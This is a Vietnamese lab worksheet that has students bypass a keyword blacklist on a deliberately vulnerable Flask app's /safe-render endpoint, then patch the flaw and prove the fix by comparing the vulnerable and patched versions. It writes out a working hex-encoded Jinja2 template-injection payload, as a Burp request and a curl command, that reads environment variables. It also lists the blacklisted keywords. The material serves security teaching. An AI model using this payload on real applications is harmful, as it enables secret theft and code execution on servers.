# CP2 — Bypass filter, Vá & Chứng minh vá (Burp: /safe-render → defense)

## Sinh viên học được gì

- Dùng **Burp Repeater** để né một **blacklist từ khóa** trên ô "Xem trước bình luận": hex-encode tên thuộc tính + đẩy chuỗi cấm sang tham số URL khác vẫn đọc được env.
- Cách **vá tại nguồn** (không render input như template, không `str(e)`) khác "vá bằng blacklist", và cách **tự chứng minh** bằng cách **gửi lại đúng request Repeater** sang bản vá và thấy nó **không còn rò**.
- Vì sao **differential** (cùng request: victim rò / defense im) thuyết phục hơn "đọc code thấy đã sửa".

Kết thúc CP2 bạn phải trả lời được: *"blacklist thất bại ở đâu, và mỗi thay đổi trong bản vá đóng đúng mắt xích nào?"*

---

## 1. Xác nhận lỗ hổng — bề mặt thứ hai và điều kiện bypass

Bề mặt CP2 là ô **"Xem trước bình luận"** (trang chi tiết truyện) → trong Burp history hiện `GET /safe-render?content=…`. Endpoint này *có* lọc, nhưng lọc sai cách.

| Điều kiện | Ở đâu | Vì sao cần |
| --- | --- | --- |
| Blacklist chuỗi thô | `victim/app.py` `/safe-render`: chặn `_`, `os`, `system`, `popen`, `globals`… trong `content` | Chỉ quét `content` dạng thô → né bằng hex/encode |
| Vẫn `render_template_string` + `str(e)` | cùng route | Qua filter là SSTI + kênh lỗi như CP1 |
| Tham số phụ không bị lọc | payload đọc `request.args.key` | Đưa tên biến cấm (`FLAG_TASK4`) qua **param khác** → `content` không chứa từ cấm |

Vì sao bypass khớp: `__globals__`, `os` viết hex (`\x5f\x5f…`) nên không khớp blacklist; `FLAG_TASK4` (chứa `_`) đẩy qua `&key=` → `content` sạch, filter cho qua, rồi `request.args.key` đọc lại tên env ở server.

---

## 2. Bypass trong Burp Repeater

1. Ở trang chi tiết truyện, bấm **"Xem trước"** một bình luận bất kỳ → bắt `GET /safe-render?content=…` trong Proxy history → **Send to Repeater**.
2. Thử `content={{ os }}` → **403** `Blocked: Suspicious content detected!` (blacklist bắt được). Nhiệm vụ: né nó.
3. Thay `content` bằng payload hex-bypass **và thêm param `key`** (Repeater cho sửa cả query string):
   ```http
   GET /safe-render?content={{ [].index(lipsum|attr("\x5f\x5fgl\x6fbals\x5f\x5f")|attr("get")("\x6fs")|attr("environ")|attr("get")(request.args.key)) }}&key=FLAG_TASK4 HTTP/1.1
   ```
   (URL-encode phần `content` bằng Ctrl+U; giữ `&key=FLAG_TASK4` ngoài phần encode.)
4. **Send** → **500**, body rò `FLAG{BYPASS_F1lt3r…}`.

> **Fallback `curl`:**
> ```bash
> curl -sG "http://localhost:5000/safe-render" \
>   --data-urlencode 'content={{ [].index(lipsum|attr("\x5f\x5fgl\x6fbals\x5f\x5f")|attr("get")("\x6fs")|attr("environ")|attr("get")(request.args.key)) }}' \
>   --data-urlencode 'key=FLAG_TASK4'
> ```

Kiểm chứng tự động: `./script.sh run` → `evidence/insecure/summary.json` `bypassLeak:true`.

---

## 3. Vá & chứng minh vá — mỗi thay đổi đóng mắt xích nào

Bản vá `defense/app.py` **giữ nguyên UI (cùng site MangaVerse)**, chỉ đổi cách xử lý input:

| Lớp vá | Ở đâu (`defense/app.py`) | Đóng mắt xích nào |
| --- | --- | --- |
| Không render input như template | `render_template('render.html', content=content)` | `content` thành **dữ liệu** → triệt tiêu SSTI (CP1 lẫn CP2) |
| Không echo exception | `logger.error(...)` + `'500 Internal Server Error'` generic | Đóng **kênh lỗi** → oracle `ValueError` không nhét được gì ra |
| Whitelist thay blacklist + `debug=False` | `safe_render` escape input; tắt debug | Không dựa vào danh sách cấm (luôn bị né); không lộ traceback |

Vì sao **fix nguồn là chính**: bỏ blacklist đi, chỉ cần không-render-template + generic-error là chuỗi khai thác đã chết.

**Chứng minh (differential) — TUẦN TỰ.** Victim (`:5000`) và defense (`:5001`) **không chạy
đồng thời** (dùng chung compose project; `up-secure` sẽ hạ `:5000`). Vì vậy làm nối tiếp:

```bash
# 1) Trên victim: Send request CP1/CP2 trong Repeater → 500 RÒ flag (đã làm ở trên).
./script.sh up-secure     # 2) dựng bản vá → http://localhost:5001/ (:5000 lúc này tắt)
```
- Trong Repeater, đổi target/Host của **đúng request đó** sang `localhost:5001` → **Send**:
  - `:5001` (defense) → **200 escaped** (hoặc 500 generic), **không có flag** → bản vá chặn.
- Muốn xem cả hai cạnh nhau: dùng cổng M3 tự động (dựng tuần tự, khỏi cần Burp):
  ```bash
  ./script.sh run-secure   # evidence/secure/summary.json: mọi verdict false
  ./script.sh regress      # dựng cả hai, assert victim rò + defense chặn → pass:true
  ./script.sh check        # node --test (12 test): detector + assert tĩnh
  ```

---

## Bài nộp và kết luận

Nộp: (1) ảnh Burp Repeater — cùng một request cho **403 → 500 rò `FLAG{BYPASS…}`** (bypass), (2) ảnh cùng request gửi `:5000` (rò) vs `:5001` (không rò), (3) output `./script.sh regress` `pass:true`. Câu kết **giải thích tại sao**: blacklist chỉ quét `content` thô nên hex-encode + đẩy tên biến qua `key` là đủ né; bản vá đóng lỗ tại nguồn (render dữ liệu thay vì template, lỗi generic) nên cùng payload trở nên vô hại.

## Câu hỏi thảo luận
- Vì sao blacklist luôn thua whitelist/không-nhận-template? Liệt kê ≥3 hướng bypass còn lại.
- Generic error + log nội bộ đánh đổi gì về khả năng debug?
- Regression gate ngăn hồi quy kiểu nào nếu ai đó vô tình thêm lại `str(e)` hoặc `render_template_string`?
